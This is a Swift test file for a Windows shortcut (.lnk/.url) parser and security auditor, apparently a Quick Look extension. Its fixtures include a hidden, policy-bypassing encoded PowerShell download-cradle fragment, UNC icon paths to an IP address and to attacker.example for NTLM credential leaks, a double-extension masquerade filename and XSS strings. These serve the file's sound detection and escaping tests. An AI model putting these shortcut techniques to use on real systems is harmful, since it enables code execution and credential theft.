import Foundation

// MARK: - Minimal Assertion Harness

private var passedTests = 0

private func expect(_ condition: @autoclosure () -> Bool, _ message: String, line: Int = #line) {
    if !condition() {
        fputs("FAIL (line \(line)): \(message)\n", stderr)
        exit(1)
    }
}

private func expectEqual<T: Equatable>(_ actual: T, _ expected: T, _ label: String = "", line: Int = #line) {
    if actual != expected {
        fputs("FAIL (line \(line)): \(label)\n  actual:   \(actual)\n  expected: \(expected)\n", stderr)
        exit(1)
    }
}

private func expectThrows(_ label: String, line: Int = #line, _ block: () throws -> Void) {
    do {
        try block()
        fputs("FAIL (line \(line)): Expected error for \(label), but succeeded.\n", stderr)
        exit(1)
    } catch {
        // Expected
    }
}

private func runTest(_ name: String, _ body: () throws -> Void) {
    do {
        try body()
        passedTests += 1
        print("  [PASS] \(name)")
    } catch {
        fputs("  [FAIL] \(name): unexpected error: \(error)\n", stderr)
        exit(1)
    }
}

// MARK: - Binary Fixture Builder

private struct BinaryBuilder {
    var bytes: [UInt8] = []

    mutating func putUInt8(_ v: UInt8) { bytes.append(v) }
    mutating func putUInt16(_ v: UInt16) {
        bytes.append(UInt8(v & 0xFF))
        bytes.append(UInt8((v >> 8) & 0xFF))
    }
    mutating func putUInt32(_ v: UInt32) {
        bytes.append(UInt8(v & 0xFF))
        bytes.append(UInt8((v >> 8) & 0xFF))
        bytes.append(UInt8((v >> 16) & 0xFF))
        bytes.append(UInt8((v >> 24) & 0xFF))
    }
    mutating func putInt32(_ v: Int32) { putUInt32(UInt32(bitPattern: v)) }
    mutating func putUInt64(_ v: UInt64) {
        putUInt32(UInt32(v & 0xFFFF_FFFF))
        putUInt32(UInt32((v >> 32) & 0xFFFF_FFFF))
    }
    mutating func putBytes(_ arr: [UInt8]) { bytes.append(contentsOf: arr) }
    mutating func putZeros(_ count: Int) { bytes.append(contentsOf: repeatElement(0, count: count)) }
    mutating func putAnsi(_ s: String, nullTerminated: Bool = false) {
        let data = s.data(using: .windowsCP1252) ?? Data(s.utf8)
        bytes.append(contentsOf: data)
        if nullTerminated { bytes.append(0) }
    }
    mutating func putUtf16LE(_ s: String, nullTerminated: Bool = false) {
        for u in s.utf16 { putUInt16(u) }
        if nullTerminated { putUInt16(0) }
    }
    mutating func patchUInt32(at offset: Int, _ v: UInt32) {
        bytes[offset] = UInt8(v & 0xFF)
        bytes[offset + 1] = UInt8((v >> 8) & 0xFF)
        bytes[offset + 2] = UInt8((v >> 16) & 0xFF)
        bytes[offset + 3] = UInt8((v >> 24) & 0xFF)
    }
    mutating func putGuid(data1: UInt32, data2: UInt16, data3: UInt16, data4: [UInt8]) {
        precondition(data4.count == 8)
        putUInt32(data1)
        putUInt16(data2)
        putUInt16(data3)
        putBytes(data4)
    }
}

private func makeHeader(
    flags: UInt32,
    attributes: UInt32 = 0x20,
    created: UInt64 = 0,
    accessed: UInt64 = 0,
    modified: UInt64 = 0,
    targetSize: UInt32 = 0,
    iconIndex: Int32 = 0,
    showCommand: UInt32 = 1,
    hotKey: UInt16 = 0
) -> [UInt8] {
    var b = BinaryBuilder()
    b.putBytes([
        0x4C, 0x00, 0x00, 0x00,
        0x01, 0x14, 0x02, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0xC0, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x46,
    ])
    b.putUInt32(flags)
    b.putUInt32(attributes)
    b.putUInt64(created)
    b.putUInt64(accessed)
    b.putUInt64(modified)
    b.putUInt32(targetSize)
    b.putInt32(iconIndex)
    b.putUInt32(showCommand)
    b.putUInt16(hotKey)
    b.putZeros(10)
    precondition(b.bytes.count == 76)
    return b.bytes
}

private func makeStringData(_ text: String, unicode: Bool) -> [UInt8] {
    var b = BinaryBuilder()
    if unicode {
        let units = Array(text.utf16)
        b.putUInt16(UInt16(units.count))
        for u in units { b.putUInt16(u) }
    } else {
        let raw = Array(text.data(using: .windowsCP1252) ?? Data(text.utf8))
        b.putUInt16(UInt16(raw.count))
        b.putBytes(raw)
    }
    return b.bytes
}

private func makeLocalLinkInfo(
    localPath: String,
    suffix: String = "",
    driveType: UInt32 = 3,
    serial: UInt32 = 0x1234_5678,
    volumeLabel: String = "OS"
) -> [UInt8] {
    var info = BinaryBuilder()
    info.putZeros(36)
    info.patchUInt32(at: 4, 36) // HeaderSize (Unicode-capable)
    info.patchUInt32(at: 8, 1)  // VolumeIDAndLocalBasePath

    // VolumeID
    let volOffset = UInt32(info.bytes.count)
    info.patchUInt32(at: 12, volOffset)
    var vol = BinaryBuilder()
    vol.putUInt32(0) // size placeholder
    vol.putUInt32(driveType)
    vol.putUInt32(serial)
    vol.putUInt32(20) // Unicode volume label marker
    vol.putUInt32(20) // Unicode volume label offset
    vol.putUtf16LE(volumeLabel, nullTerminated: true)
    vol.patchUInt32(at: 0, UInt32(vol.bytes.count))
    info.putBytes(vol.bytes)

    // LocalBasePath (ANSI & Unicode)
    info.patchUInt32(at: 16, UInt32(info.bytes.count))
    info.putAnsi(localPath, nullTerminated: true)
    info.patchUInt32(at: 28, UInt32(info.bytes.count))
    info.putUtf16LE(localPath, nullTerminated: true)

    // CommonPathSuffix (ANSI & Unicode)
    info.patchUInt32(at: 24, UInt32(info.bytes.count))
    info.putAnsi(suffix, nullTerminated: true)
    info.patchUInt32(at: 32, UInt32(info.bytes.count))
    info.putUtf16LE(suffix, nullTerminated: true)

    info.patchUInt32(at: 0, UInt32(info.bytes.count))
    return info.bytes
}

private func makeNetworkLinkInfo(share: String, suffix: String) -> [UInt8] {
    var info = BinaryBuilder()
    info.putZeros(36)
    info.patchUInt32(at: 4, 36)
    info.patchUInt32(at: 8, 2) // CommonNetworkRelativeLinkAndPathSuffix

    var net = BinaryBuilder()
    net.putZeros(28)
    net.patchUInt32(at: 8, 28) // NetNameOffset > 20 signals wide header
    net.putAnsi(share, nullTerminated: true)
    net.patchUInt32(at: 20, UInt32(net.bytes.count))
    net.putUtf16LE(share, nullTerminated: true)
    net.patchUInt32(at: 0, UInt32(net.bytes.count))

    info.patchUInt32(at: 20, UInt32(info.bytes.count))
    info.putBytes(net.bytes)

    info.patchUInt32(at: 24, UInt32(info.bytes.count))
    info.putAnsi(suffix, nullTerminated: true)
    info.patchUInt32(at: 32, UInt32(info.bytes.count))
    info.putUtf16LE(suffix, nullTerminated: true)

    info.patchUInt32(at: 0, UInt32(info.bytes.count))
    return info.bytes
}

private func makeIdListWithBeef0004(drive: String, shortName: String, longUnicodeName: String) -> [UInt8] {
    var list = BinaryBuilder()

    // Root folder item: My Computer {20d04fe0-3aea-1069-a2d8-08002b30309d}
    list.putUInt16(20)
    list.putUInt8(0x1F)
    list.putUInt8(0x50)
    list.putGuid(
        data1: 0x20D0_4FE0, data2: 0x3AEA, data3: 0x1069,
        data4: [0xA2, 0xD8, 0x08, 0x00, 0x2B, 0x30, 0x30, 0x9D]
    )

    // Volume item: drive (e.g. "C:\")
    var volItem = BinaryBuilder()
    volItem.putUInt16(25)
    volItem.putUInt8(0x2F)
    volItem.putAnsi(drive, nullTerminated: true)
    while volItem.bytes.count < 25 { volItem.putUInt8(0) }
    list.putBytes(volItem.bytes)

    // File item (0x32 = ANSI file entry + Beef0004 v9 Unicode long name extension)
    var fileItem = BinaryBuilder()
    fileItem.putUInt16(0) // length placeholder
    fileItem.putUInt8(0x32) // file, ANSI short name
    fileItem.putUInt8(0x00)
    fileItem.putUInt32(1024) // size
    fileItem.putUInt32(0)    // DOS date/time
    fileItem.putUInt16(0x20) // archive attr
    fileItem.putAnsi(shortName, nullTerminated: true)
    if fileItem.bytes.count % 2 != 0 { fileItem.putUInt8(0) }

    // 0xBEEF0004 version 9 extension block
    var ext = BinaryBuilder()
    ext.putUInt16(0) // ext size placeholder
    ext.putUInt16(9) // version 9
    ext.putUInt32(0xBEEF_0004)
    ext.putZeros(28) // header up to offset 36 (8 + 28 = 36)
    ext.putUInt16(0) // localized offset = 0
    ext.putUInt32(0) // v8 extra
    ext.putUInt32(0) // v9 extra -> string begins at offset 46
    ext.putUtf16LE(longUnicodeName, nullTerminated: true)
    let extLen = UInt16(ext.bytes.count)
    ext.bytes[0] = UInt8(extLen & 0xFF)
    ext.bytes[1] = UInt8((extLen >> 8) & 0xFF)

    fileItem.putBytes(ext.bytes)
    let fileLen = UInt16(fileItem.bytes.count)
    fileItem.bytes[0] = UInt8(fileLen & 0xFF)
    fileItem.bytes[1] = UInt8((fileLen >> 8) & 0xFF)
    list.putBytes(fileItem.bytes)

    // Terminal 0x0000
    list.putUInt16(0)

    var wrapped = BinaryBuilder()
    wrapped.putUInt16(UInt16(list.bytes.count))
    wrapped.putBytes(list.bytes)
    return wrapped.bytes
}

private func makeEnvBlock(signature: UInt32, path: String) -> [UInt8] {
    var b = BinaryBuilder()
    b.putUInt32(788)
    b.putUInt32(signature)
    var ansi = Array((path.data(using: .windowsCP1252) ?? Data(path.utf8)).prefix(259))
    ansi.append(0)
    b.putBytes(ansi)
    b.putZeros(260 - ansi.count)

    var wideUnits = Array(path.utf16.prefix(259))
    wideUnits.append(0)
    for u in wideUnits { b.putUInt16(u) }
    b.putZeros(520 - wideUnits.count * 2)
    precondition(b.bytes.count == 788)
    return b.bytes
}

private func makeUuidV1Fields(unixMs: Int64, clockSeq: UInt16, mac: [UInt8]) -> (UInt32, UInt16, UInt16, [UInt8]) {
    precondition(mac.count == 6)
    let uuidEpochToUnixMs: Int64 = 12_219_292_800_000
    let ticks = UInt64(unixMs + uuidEpochToUnixMs) * 10_000
    let timeLow = UInt32(ticks & 0xFFFF_FFFF)
    let timeMid = UInt16((ticks >> 32) & 0xFFFF)
    let timeHi = UInt16((ticks >> 48) & 0x0FFF) | 0x1000 // version 1
    let clkHi = UInt8(((clockSeq >> 8) & 0x3F) | 0x80)    // RFC 4122 variant
    let clkLo = UInt8(clockSeq & 0xFF)
    return (timeLow, timeMid, timeHi, [clkHi, clkLo] + mac)
}

private func makeTrackerBlock(
    machineId: String,
    droidObjUnixMs: Int64,
    droidClockSeq: UInt16,
    droidMac: [UInt8],
    birthObjUnixMs: Int64,
    birthMac: [UInt8]
) -> [UInt8] {
    var b = BinaryBuilder()
    b.putUInt32(96)
    b.putUInt32(0xA000_0003)
    b.putUInt32(88)
    b.putUInt32(0)

    let machBytes = Array(machineId.utf8.prefix(15))
    b.putBytes(machBytes)
    b.putZeros(16 - machBytes.count)

    // DroidVolume (v4 dummy)
    b.putGuid(data1: 0x1111_2222, data2: 0x3333, data3: 0x4444, data4: [0x88, 0x99, 1, 2, 3, 4, 5, 6])
    // DroidObject (UUIDv1)
    let dObj = makeUuidV1Fields(unixMs: droidObjUnixMs, clockSeq: droidClockSeq, mac: droidMac)
    b.putGuid(data1: dObj.0, data2: dObj.1, data3: dObj.2, data4: dObj.3)
    // BirthVolume (v4 dummy)
    b.putGuid(data1: 0xAAAA_BBBB, data2: 0xCCCC, data3: 0x4DDD, data4: [0x88, 0x99, 6, 5, 4, 3, 2, 1])
    // BirthObject (UUIDv1)
    let bObj = makeUuidV1Fields(unixMs: birthObjUnixMs, clockSeq: 0x0042, mac: birthMac)
    b.putGuid(data1: bObj.0, data2: bObj.1, data3: bObj.2, data4: bObj.3)

    precondition(b.bytes.count == 96)
    return b.bytes
}

private func filetimeFromUnixMs(_ unixMs: Int64) -> UInt64 {
    UInt64(unixMs + 11_644_473_600_000) * 10_000
}

// MARK: - Test Suite

@main
struct LnkQuickLookTests {
    static func main() {
        print("Running LnkAssistant Quick Look Extension Tests...")

// 1. Unicode local .lnk with IDList (0xBEEF0004), LinkInfo, Timestamps, Hotkey, RunAsUser
runTest("Unicode local .lnk + Beef0004 + FILETIME + RunAsAdmin") {
    // 2025-03-15T10:20:30.123Z = 1742034030123 ms since Unix epoch
    let tsCreated: Int64 = 1_742_034_030_123
    let tsModified: Int64 = 1_742_120_430_456
    let tsAccessed: Int64 = 1_742_206_830_789

    // Flags: IDList(0x1) | LinkInfo(0x2) | Name(0x4) | WorkingDir(0x10) | Arguments(0x20) | Icon(0x40) | Unicode(0x80) | RunAsUser(0x2000)
    let flags: UInt32 = 0x0000_20F7
    var raw = BinaryBuilder()
    raw.putBytes(makeHeader(
        flags: flags,
        attributes: 0x20,
        created: filetimeFromUnixMs(tsCreated),
        accessed: filetimeFromUnixMs(tsAccessed),
        modified: filetimeFromUnixMs(tsModified),
        targetSize: 204_800,
        iconIndex: -42,
        showCommand: 3, // Maximized
        hotKey: 0x064E  // Ctrl + Alt + N
    ))
    raw.putBytes(makeIdListWithBeef0004(drive: "C:\\", shortName: "WEEKLY~1.TXT", longUnicodeName: "Weekly Notes 2026.txt"))
    raw.putBytes(makeLocalLinkInfo(
        localPath: "C:\\Windows\\System32\\notepad.exe",
        suffix: "",
        driveType: 3,
        serial: 0xDEADBEEF,
        volumeLabel: "Windows"
    ))
    raw.putBytes(makeStringData("Open weekly notes", unicode: true))
    raw.putBytes(makeStringData("C:\\Users\\Alice\\Documents", unicode: true))
    raw.putBytes(makeStringData("\"Weekly Notes 2026.txt\"", unicode: true))
    raw.putBytes(makeStringData("C:\\Windows\\System32\\notepad.exe", unicode: true))
    raw.putUInt32(0) // TerminalBlock

    let model = try LnkMiniParser.parse(data: Data(raw.bytes), fileName: "Weekly notes.lnk")
    expectEqual(model.kind, .lnk)
    expectEqual(model.target, "C:\\Windows\\System32\\notepad.exe")
    expectEqual(model.sources.idList, "C:\\Weekly Notes 2026.txt")
    expectEqual(model.sources.rootFolder, "My Computer {20d04fe0-3aea-1069-a2d8-08002b30309d}")
    expectEqual(model.sources.driveType, "Fixed")
    expectEqual(model.sources.volumeSerial, "0xdeadbeef")
    expectEqual(model.sources.volumeLabel, "Windows")
    expectEqual(model.description, "Open weekly notes")
    expectEqual(model.workingDir, "C:\\Users\\Alice\\Documents")
    expectEqual(model.arguments, "\"Weekly Notes 2026.txt\"")
    expectEqual(model.iconLocation, "C:\\Windows\\System32\\notepad.exe")
    expectEqual(model.iconIndex, -42)
    expectEqual(model.windowMode, "Maximized")
    expectEqual(model.hotKey, "Ctrl + Alt + N")
    expectEqual(model.runAsAdmin, true)
    expectEqual(model.targetSize, 204_800)
    expectEqual(model.createdUtc, "2025-03-15T10:20:30.123Z")
    expectEqual(model.modifiedUtc, "2025-03-16T10:20:30.456Z")
    expectEqual(model.accessedUtc, "2025-03-17T10:20:30.789Z")
    expect(model.audit.findings.contains { $0.ruleId == "RUN-AS-ADMIN" }, "Expected RUN-AS-ADMIN finding")
    expectEqual(model.fileSha256.count, 64)
}

// 2. Relative & Legacy ANSI .lnk + Env/Icon/KnownFolder/Shim ExtraData blocks
runTest("Relative legacy ANSI .lnk + EnvironmentVariable & IconEnvironment blocks") {
    // Flags: Name(0x4) | RelativePath(0x8) | PreferEnvironmentPath(0x02000000), NOT Unicode
    let flags: UInt32 = 0x0200_000C
    var raw = BinaryBuilder()
    raw.putBytes(makeHeader(flags: flags))
    raw.putBytes(makeStringData("Café notes", unicode: false))
    raw.putBytes(makeStringData("..\\Docs\\Q4.pdf", unicode: false))
    raw.putBytes(makeEnvBlock(signature: 0xA000_0001, path: "%SystemRoot%\\System32\\calc.exe"))
    raw.putBytes(makeEnvBlock(signature: 0xA000_0007, path: "%SystemRoot%\\System32\\calc.exe"))
    // KnownFolderDataBlock (Desktop)
    raw.putUInt32(28)
    raw.putUInt32(0xA000_000B)
    raw.putGuid(
        data1: 0xB4BF_CC3A, data2: 0xDB2C, data3: 0x424C,
        data4: [0xB0, 0x29, 0x7F, 0xE9, 0x9A, 0x87, 0xC6, 0x41]
    )
    raw.putUInt32(0)
    raw.putUInt32(0) // TerminalBlock

    let model = try LnkMiniParser.parse(data: Data(raw.bytes), fileName: "Calc.lnk")
    expectEqual(model.description, "Café notes")
    expectEqual(model.relativePath, "..\\Docs\\Q4.pdf")
    expectEqual(model.sources.envTarget, "%SystemRoot%\\System32\\calc.exe")
    expectEqual(model.sources.envIcon, "%SystemRoot%\\System32\\calc.exe")
    expectEqual(model.target, "%SystemRoot%\\System32\\calc.exe")
    expectEqual(model.iconLocation, "%SystemRoot%\\System32\\calc.exe")
    expectEqual(model.knownFolder, "Desktop {b4bfcc3a-db2c-424c-b029-7fe99a87c641}")
    expectEqual(model.audit.level, .clean)
}

// 3. UNC Network Share LinkInfo
runTest("UNC network share LinkInfo parsing & warning") {
    let flags: UInt32 = 0x0000_0082 // LinkInfo | Unicode
    var raw = BinaryBuilder()
    raw.putBytes(makeHeader(flags: flags))
    raw.putBytes(makeNetworkLinkInfo(share: "\\\\fileserver\\shared", suffix: "Reports\\Budget.xlsx"))
    raw.putUInt32(0)

    let model = try LnkMiniParser.parse(data: Data(raw.bytes), fileName: "Budget.lnk")
    expectEqual(model.sources.networkShare, "\\\\fileserver\\shared")
    expectEqual(model.target, "\\\\fileserver\\shared\\Reports\\Budget.xlsx")
    expect(model.audit.findings.contains { $0.ruleId == "NTLM-UNC-TARGET" }, "Expected NTLM-UNC-TARGET finding")
}

// 4. TrackerDataBlock UUIDv1 MAC address, timestamp & clock sequence extraction
runTest("TrackerDataBlock (0xA0000003) Machine ID + UUIDv1 MAC & UTC timestamp") {
    let objMs: Int64 = 1_742_034_030_123 // 2025-03-15T10:20:30.123Z
    let birthMs: Int64 = 1_700_000_000_000 // 2023-11-14T22:13:20.000Z

    let flags: UInt32 = 0x0000_0088 // RelativePath | Unicode
    var raw = BinaryBuilder()
    raw.putBytes(makeHeader(flags: flags))
    raw.putBytes(makeStringData("readme.txt", unicode: true))
    raw.putBytes(makeTrackerBlock(
        machineId: "WORKSTATION-07",
        droidObjUnixMs: objMs,
        droidClockSeq: 0x1234,
        droidMac: [0x00, 0x1A, 0x2B, 0x3C, 0x4D, 0x5E],
        birthObjUnixMs: birthMs,
        birthMac: [0x02, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF]
    ))
    raw.putUInt32(0)

    let model = try LnkMiniParser.parse(data: Data(raw.bytes), fileName: "tracked.lnk")
    guard let tracker = model.tracker else {
        expect(false, "TrackerDataBlock was not parsed")
        return
    }
    expectEqual(tracker.machineId, "WORKSTATION-07")
    expectEqual(tracker.macAddress, "00:1A:2B:3C:4D:5E")
    expectEqual(tracker.birthMacAddress, "02:BB:CC:DD:EE:FF")
    expectEqual(tracker.macIsMulticastOrLocal, false)
    expectEqual(tracker.createdUtc, "2025-03-15T10:20:30.123Z")
    expectEqual(tracker.birthCreatedUtc, "2023-11-14T22:13:20.000Z")
    expectEqual(tracker.clockSequence, 0x1234)
}

// 5. Malicious CVE-2025-9491 padded PowerShell + UNC NTLM icon + Double extension + Trailing ZIP overlay
runTest("Malicious CVE-2025-9491 + LOLBin + Base64 PS + NTLM icon + Trailing ZIP overlay") {
    let flags: UInt32 = 0x0000_20EA // LinkInfo(0x2) | RelativePath(0x8) | Arguments(0x20) | Icon(0x40) | Unicode(0x80) | RunAsUser(0x2000)
    let paddedArgs = String(repeating: " ", count: 280) + "\t\n\t\n" +
        "-w hidden -nop -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"

    var raw = BinaryBuilder()
    raw.putBytes(makeHeader(flags: flags, showCommand: 7)) // Minimized
    raw.putBytes(makeLocalLinkInfo(localPath: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"))
    raw.putBytes(makeStringData("..\\..\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", unicode: true))
    raw.putBytes(makeStringData(paddedArgs, unicode: true))
    raw.putBytes(makeStringData("\\\\198.51.100.10\\public\\acrobat_pdf.ico", unicode: true))
    raw.putUInt32(0) // TerminalBlock

    // Appended trailing ZIP overlay after TerminalBlock
    let overlayOffset = raw.bytes.count
    raw.putBytes([0x50, 0x4B, 0x03, 0x04, 0x14, 0x00, 0x00, 0x00, 0x08, 0x00, 0xDE, 0xAD, 0xBE, 0xEF, 0xCA, 0xFE])

    let model = try LnkMiniParser.parse(data: Data(raw.bytes), fileName: "Invoice_2026.pdf.lnk")
    expectEqual(model.audit.level, .critical)
    expectEqual(model.audit.score, 100)

    let ruleIds = Set(model.audit.findings.map(\.ruleId))
    for expectedRule in [
        "CVE-2025-9491",
        "LOLBIN-TARGET",
        "PS-OBFUSCATION",
        "NTLM-UNC-ICON",
        "ICON-MASQUERADE",
        "TRAILING-OVERLAY",
        "HIDDEN-WINDOW",
        "RUN-AS-ADMIN",
    ] {
        expect(ruleIds.contains(expectedRule), "Missing expected security rule: \(expectedRule)")
    }

    guard let overlay = model.overlay else {
        expect(false, "Expected trailing overlay info")
        return
    }
    expectEqual(overlay.offset, overlayOffset)
    expectEqual(overlay.size, 16)
    expectEqual(overlay.magicDescription, "ZIP Archive (PK)")
    expectEqual(overlay.sha256.count, 64)

    let html = PreviewRenderer.renderHTML(model)
    expect(html.contains("CRITICAL RISK"), "HTML missing CRITICAL RISK badge")
    expect(html.contains("CVE-2025-9491"), "HTML missing CVE-2025-9491 warning")
    expect(html.contains("NTLM-UNC-ICON"), "HTML missing NTLM-UNC-ICON warning")
    expect(html.contains("ZIP Archive (PK)"), "HTML missing trailing overlay magic")
    expect(html.contains("@media (prefers-color-scheme: dark)"), "HTML missing dark mode stylesheet")
    expect(html.contains("default-src 'none'"), "HTML missing strict CSP meta tag")
}

// 6. .url INI parsing (benign & malicious)
runTest(".url INI parsing (benign HTTPS & malicious SMB/NTLM IconFile)") {
    let benignUrl = """
    [InternetShortcut]
    URL=https://github.com/MMitsuha/LnkAssistant
    IconFile=C:\\Program Files\\Browser\\app.ico
    IconIndex=2
    WorkingDirectory=C:\\Users\\Alice
    HotKey=1601
    Modified=00803E556B95DB0100
    """
    let benignModel = try LnkMiniParser.parse(data: Data(benignUrl.utf8), fileName: "LnkAssistant.url")
    expectEqual(benignModel.kind, .url)
    expectEqual(benignModel.target, "https://github.com/MMitsuha/LnkAssistant")
    expectEqual(benignModel.iconLocation, "C:\\Program Files\\Browser\\app.ico")
    expectEqual(benignModel.iconIndex, 2)
    expectEqual(benignModel.workingDir, "C:\\Users\\Alice")
    expectEqual(benignModel.hotKey, "Ctrl + Alt + A")
    expect(benignModel.modifiedUtc?.hasSuffix("Z") == true, "Expected decoded UTC timestamp for Modified=")
    expectEqual(benignModel.audit.level, .clean)

    let maliciousUrl = """
    [InternetShortcut]
    URL=file://\\\\attacker.example\\share\\payload.exe
    IconFile=\\\\attacker.example\\share\\leak.ico
    IconIndex=0
    """
    let malModel = try LnkMiniParser.parse(data: Data(maliciousUrl.utf8), fileName: "Statement.pdf.url")
    expectEqual(malModel.audit.level, .critical)
    let rules = Set(malModel.audit.findings.map(\.ruleId))
    expect(rules.contains("URL-FILE-PROTOCOL"), "Expected URL-FILE-PROTOCOL")
    expect(rules.contains("NTLM-UNC-ICON"), "Expected NTLM-UNC-ICON")
    expect(rules.contains("ICON-MASQUERADE"), "Expected ICON-MASQUERADE")
}

// 7. HTML XSS Escaping Verification
runTest("HTML escaping neutralizes <script> and attribute injection in shortcut fields") {
    let flags: UInt32 = 0x0000_00AC // Name(0x4) | RelativePath(0x8) | Arguments(0x20) | Unicode(0x80)
    var raw = BinaryBuilder()
    raw.putBytes(makeHeader(flags: flags))
    raw.putBytes(makeStringData("<script>alert(\"xss\")</script> & 'quotes'", unicode: true))
    raw.putBytes(makeStringData("..\\<img src=x onerror=alert(1)>.txt", unicode: true))
    raw.putBytes(makeStringData("\"><svg/onload=alert(2)>", unicode: true))
    raw.putUInt32(0)

    let model = try LnkMiniParser.parse(data: Data(raw.bytes), fileName: "<b>evil</b>.lnk")
    let html = PreviewRenderer.renderHTML(model)

    expect(!html.contains("<script>"), "Raw <script> tag leaked into HTML!")
    expect(!html.contains("<img src=x"), "Raw <img> tag leaked into HTML!")
    expect(!html.contains("<svg/onload"), "Raw <svg> tag leaked into HTML!")
    expect(!html.contains("<b>evil</b>"), "Raw <b> tag in filename leaked into HTML!")
    expect(html.contains("&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt; &amp; &#39;quotes&#39;"), "Escaped script text missing")
    expect(html.contains("&lt;b&gt;evil&lt;/b&gt;.lnk"), "Escaped filename missing")

    let errHtml = PreviewRenderer.renderErrorHTML(fileName: "<script>bad</script>.lnk", message: "Reason: <img src=x>")
    expect(!errHtml.contains("<script>bad"), "Raw <script> leaked in error HTML")
    expect(!errHtml.contains("<img src=x>"), "Raw <img> leaked in error HTML")
}

// 8. Strict Bounds Checking & Truncation Resilience
runTest("Bounds checking rejects truncated, malformed, and oversized inputs cleanly") {
    let flags: UInt32 = 0x0000_0083 // IDList | LinkInfo | Unicode
    var valid = BinaryBuilder()
    valid.putBytes(makeHeader(flags: flags))
    valid.putBytes(makeIdListWithBeef0004(drive: "C:\\", shortName: "A.TXT", longUnicodeName: "Alpha.txt"))
    valid.putBytes(makeLocalLinkInfo(localPath: "C:\\Alpha.txt"))
    valid.putUInt32(0)

    // Every strict prefix must throw cleanly without trapping
    for len in 0 ..< valid.bytes.count {
        let prefix = Data(valid.bytes.prefix(len))
        expectThrows("truncated prefix length \(len)") {
            _ = try LnkMiniParser.parseLnk(data: prefix)
        }
    }

    // Corrupted CLSID
    var badSig = valid.bytes
    badSig[4] = 0xFF
    expectThrows("corrupted CLSID") {
        _ = try LnkMiniParser.parse(data: Data(badSig))
    }

    // Oversized input rejected by maxBytes limit
    expectThrows("oversized file") {
        _ = try LnkMiniParser.parseLnk(data: Data(valid.bytes), maxBytes: 32)
    }

    // Invalid ExtraData block size (5 bytes, neither terminal < 4 nor valid >= 8)
    var badExtra = BinaryBuilder()
    badExtra.putBytes(makeHeader(flags: 0))
    badExtra.putUInt32(5)
    badExtra.putZeros(8)
    expectThrows("invalid ExtraData block size 5") {
        _ = try LnkMiniParser.parseLnk(data: Data(badExtra.bytes))
    }

    // Out-of-bounds LinkInfo ANSI & Unicode offsets
    var badLinkInfoAnsi = BinaryBuilder()
    badLinkInfoAnsi.putBytes(makeHeader(flags: 0x02))
    var infoAnsi = makeLocalLinkInfo(localPath: "C:\\test.txt")
    infoAnsi[16] = 0xFF; infoAnsi[17] = 0xFF; infoAnsi[18] = 0xFF; infoAnsi[19] = 0x7F
    badLinkInfoAnsi.putBytes(infoAnsi)
    badLinkInfoAnsi.putUInt32(0)
    expectThrows("out-of-bounds LinkInfo ANSI local path offset") {
        _ = try LnkMiniParser.parseLnk(data: Data(badLinkInfoAnsi.bytes))
    }

    var badLinkInfoWide = BinaryBuilder()
    badLinkInfoWide.putBytes(makeHeader(flags: 0x02))
    var infoWide = makeLocalLinkInfo(localPath: "C:\\test.txt")
    infoWide[28] = 0xFF; infoWide[29] = 0xFF; infoWide[30] = 0xFF; infoWide[31] = 0x7F
    badLinkInfoWide.putBytes(infoWide)
    badLinkInfoWide.putUInt32(0)
    expectThrows("out-of-bounds LinkInfo Unicode local path offset") {
        _ = try LnkMiniParser.parseLnk(data: Data(badLinkInfoWide.bytes))
    }
}

        print("All \(passedTests) test groups passed successfully!")
    }
}
